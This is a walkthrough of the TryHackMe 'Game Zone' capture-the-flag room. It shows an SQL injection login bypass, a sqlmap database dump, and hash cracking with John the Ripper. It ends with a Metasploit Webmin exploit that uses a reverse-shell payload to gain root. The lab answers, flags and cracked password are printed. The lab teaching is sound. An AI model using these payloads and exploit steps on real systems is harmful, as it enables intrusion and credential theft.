# Game Zone | TryHackMe : https://tryhackme.com/room/gamezone


![Agent 47](http://www.impawards.com/2015/posters/hitman_agent_forty_seven.jpg)


Description : Learn to hack into this machine. Understand how to use SQLMap, crack some passwords, reveal services using a reverse SSH tunnel and escalate your privileges to root!

***

## Task 1 |  Deploy the vulnerable machine 
About starting the VM and checking if you can see the website.

### Question 1:  What is the name of the large cartoon avatar holding a sniper on the forum?
First question is something I know by heart; as I was a big fan of the franchise when it was still good (or I was less jaded).

### ##Answer##
The answer is of course: _**Agent 47**_

### Standard Rcon for new Machines.

1. Run Nmap Initial Scan (-A)
[Initial Nmap Scan](https://github.com/Talonzor/tryhackme-writups/blob/main/gamezone/nmap_all_ports.txt)
Quick scan to find the important ports

2. Run Gobuster
[Gobuster Medium full list](https://github.com/Talonzor/tryhackme-writups/blob/main/gamezone/gobuster_full_main.txt)
Since i saw Port 80 was open, see if we can find some interesting folders

3. Run nmap Full Portscan
While i am doing other things, scan all ports to see if something comes up.
[https://github.com/Talonzor/tryhackme-writups/blob/main/gamezone/nmap_all_ports.txt](nmap -p-)
***

## Task 2 | Obtain access via SQLi 
I navigate through the site with Burp Suite Proxy enabled so i can check the webpages loaded later.
I investigate the login POST and attempt to insert basic SQL as the Task Describes. I send the request to the repeater and insert 
	`' OR 1=1 -- -` 
to the username as described in the task: 
_Use ' or 1=1 -- - as your username and leave the password blank._

![Request](https://github.com/Talonzor/tryhackme-writups/blob/main/gamezone/images/burp_login_call)

**Applying the SQLI to this POST gives us the following request:**

```
	POST /index.php HTTP/1.1
	Host: 10.10.70.215
	Content-Length: 54
	Cache-Control: max-age=0
	Upgrade-Insecure-Requests: 1
	Origin: http://10.10.195.247
	Content-Type: application/x-www-form-urlencoded
	User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/88.0.4324.150 Safari/537.36
	Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
	Referer: http://10.10.195.247/
	Accept-Encoding: gzip, deflate
	Accept-Language: en-US,en;q=0.9
	Cookie: PHPSESSID=aip85smbfapug48ravs1ros022
	Connection: close

	username=' or 1=1 -- -&password=&x=20&y=6
```

**This gives us the Login success and redirects us:**
```
	HTTP/1.1 302 Found
	Date: Wed, 07 Jul 2021 10:08:26 GMT
	Server: Apache/2.4.18 (Ubuntu)
	Expires: Thu, 19 Nov 1981 08:52:00 GMT
	Cache-Control: no-store, no-cache, must-revalidate
	Pragma: no-cache
	Location: portal.php
	Content-Length: 4502
	Connection: close
	Content-Type: text/html; charset=UTF-8
```

### Answer 
Note the _Location: portal.php_ header in the response.

The answer is ofcourse:	_**portal.php**_

***

## Task 3 | Using SQLMap

When navigating to portal.php, you can tell its a search field searching through a database.

By searching for "%" it shows all results, letting me know it at least works.

The task calls to use SQLMap and Burpsuite to figure out injection opportunities.

I saved the request into a file to be used with SQLmap later on.
[Saved Request](https://github.com/Talonzor/tryhackme-writups/blob/main/gamezone/requests/portal_search)

I then ran sqlmap on this saved request with dbms=mysql:

`sqlmap -r ./portal_search --dbms=mysql --dump`

It neatly displays the found user details and other tables:
[https://github.com/Talonzor/tryhackme-writups/blob/main/gamezone/sqlmap_output.txt](SQLmap Output)
````
Database: db
Table: users
[1 entry]
+------------------------------------------------------------------+----------+
| pwd                                                              | username |
+------------------------------------------------------------------+----------+
| ab5db915fc9cea6c78df88106c6500c57f2b52901ca6c0c6218f04122c3efd14 | agent47  |
+------------------------------------------------------------------+----------+
~~ SNIP ~~
Database: db
Table: post
[5 entries]
+----+--------------------------------+--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+
| id | name                           | description                                                                                                                                                                                            |
+----+--------------------------------+--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+
| 1  | Mortal Kombat 11               | Its a rare fighting game that hits just about every note as strongly as Mortal Kombat 11 does. Everything from its methodical and deep combat.                                                         |
| 2  | Marvel Ultimate Alliance 3     | Switch owners will find plenty of content to chew through, particularly with friends, and while it may be the gaming equivalent to a Hulk Smash, that isnt to say that it isnt a rollicking good time. |
| 3  | SWBF2 2005                     | Best game ever                                                                                                                                                                                         |
| 4  | Hitman 2                       | Hitman 2 doesnt add much of note to the structure of its predecessor and thus feels more like Hitman 1.5 than a full-blown sequel. But thats not a bad thing.                                          |
| 5  | Call of Duty: Modern Warfare 2 | When you look at the total package, Call of Duty: Modern Warfare 2 is hands-down one of the best first-person shooters out there, and a truly amazing offering across any system.                      |
+----+--------------------------------+--------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+

````

### Answer(s):
**In the users table, what is the hashed password?**
	_**ab5db915fc9cea6c78df88106c6500c57f2b52901ca6c0c6218f04122c3efd14**_
**What was the username associated with the hashed password?**
	_**agent47**_
**What was the other table name?**
	_**post**_

***

## Task 4 | Cracking a password with JohnTheRipper 
I copy-pasted the hash from SQLMap into a hash.txt file and ran:
`john --format=raw-sha256 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt`
This produces : _**videogamer124**_ as a password.

_A bit of a Detour_

I attempted to ssh to the machine, but it seems it was not responding to my SSH, so I restarted the machine but it still did not get past a specific stage.

`ssh agent47@10.10.195.247`
	
This caused a timeout, or rather non-responsive SSH. I was confused so debugged the ssh connection by adding -v and checking what its stuck on

After I restarted the Machine it didn't work either so I debugged ssh by adding the -v flag.
	it was stuck on 
	`debug1: expecting SSH2_MSG_KEX_ECDH_REPLY`
	After some googling i found this and applied it to both my tun0 and eth0 interface, after that it worked!
		https://serverfault.com/questions/210408/cannot-ssh-debug1-expecting-ssh2-msg-kex-dh-gex-reply
	
_*Detour Over*_

## Question : What is the user flag?
Anyways; When ssh finally worked with the found username and password;

Checked the Home Directory for user47 and found user.txt:
```
agent47@gamezone:~$ ls
user.txt
agent47@gamezone:~$ cat user.txt 
649ac17b1480ac13ef1e4fa579dac95c
```
### Answer: _**649ac17b1480ac13ef1e4fa579dac95c**_

***

## Task 5 | Exposing services with reverse SSH tunnels 

Lets see what ports are open on the target machine

```
gent47@gamezone:~$ ss -tulpn
Netid State      Recv-Q Send-Q                               Local Address:Port                                              Peer Address:Port              
udp   UNCONN     0      0                                                *:10000                                                        *:*                  
udp   UNCONN     0      0                                                *:68                                                           *:*                  
tcp   LISTEN     0      80                                       127.0.0.1:3306                                                         *:*                  
tcp   LISTEN     0      128                                              *:10000                                                        *:*                  
tcp   LISTEN     0      128                                              *:22                                                           *:*                  
tcp   LISTEN     0      128                                             :::80                                                          :::*                  
tcp   LISTEN     0      128                                             :::22                                                          :::*                  
```

When creating a tunnel from Remote machine to my machine I executed the following command (Suggested by the Room):
`ssh -L 10000:localhost:10000 agent47@10.10.195.247`

This means http://localhost:10000 is now available on my own Machine, and we see a Webmin CMS Login page.

## Question : What is the name of the exposed CMS?
### Answer : _**Webmin**_ 

## Question: What is the CMS version?
We can investigate this by looking at the returned HTTP headers from a failed login attempt.

```
HTTP/1.0 200 Document follows
Date: Wed, 7 Jul 2021 15:15:13 GMT
Server: MiniServ/1.580
Connection: close
Set-Cookie: testing=1; path=/
pragma: no-cache
Expires: Thu, 1 Jan 1970 00:00:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Cache-Control: post-check=0, pre-check=0
Content-type: text/html; Charset=iso-8859-1
```

### Answer
Server: MiniServ/1.580
_**1.580**_

The Hint for this question was: can you use some other credentials.

On further inspection I was able to login with the ssh user/pass
`agent47 | videogamer124`
and obtained access to the Webmin panel.

***


##  Task 6  | Privilege Escalation with Metasploit 

It wants us to use Metasploit to find an exploit for Webmin 1.580. lets do it;

First I checked exploit-db if there is any known exploits for this version of Webmin:

https://www.exploit-db.com/exploits/21851

I see its a Metasploit exploit, so lets launch up metasploit.

`msfconsole`
	
Then we search for an exploit for webmin

`use webmin`

A list presents itself, I select the first one
```
msf6 > use webmin

Matching Modules
================

   #  Name                                         Disclosure Date  Rank       Check  Description
   -  ----                                         ---------------  ----       -----  -----------
   0  exploit/unix/webapp/webmin_show_cgi_exec     2012-09-06       excellent  Yes    Webmin /file/show.cgi Remote Command Execution
   1  auxiliary/admin/webmin/file_disclosure       2006-06-30       normal     No     Webmin File Disclosure
   2  exploit/linux/http/webmin_packageup_rce      2019-05-16       excellent  Yes    Webmin Package Updates Remote Command Execution
   3  exploit/unix/webapp/webmin_upload_exec       2019-01-17       excellent  Yes    Webmin Upload Authenticated RCE
   4  auxiliary/admin/webmin/edit_html_fileaccess  2012-09-06       normal     No     Webmin edit_html.cgi file Parameter Traversal Arbitrary File Access
   5  exploit/linux/http/webmin_backdoor           2019-08-10       excellent  Yes    Webmin password_change.cgi Backdoor
  
msf6 > use 0
```
Lets see what we have to set for this exploit to work
	`show options`
and set 
````
	set RHOST = 127.0.0.1
	set SSL = false
	
Then we have to select a payload to make a reverse shell for us after successful exploit:
	set PAYLOAD cmd/unix/reverse
	set LHOST = <LOCAL tun0 IP>
	set LPORT = 4444
````

Then we execute the exploit by calling
`run`

The exploit was executed and shows it opened a session.
```
whoami
root
```


## Question : What is the root flag?

```
cd /root
ls
root.txt
cat root.txt    
```
## Answer
_**a4b945830144bdd71908d12d902adeee**_
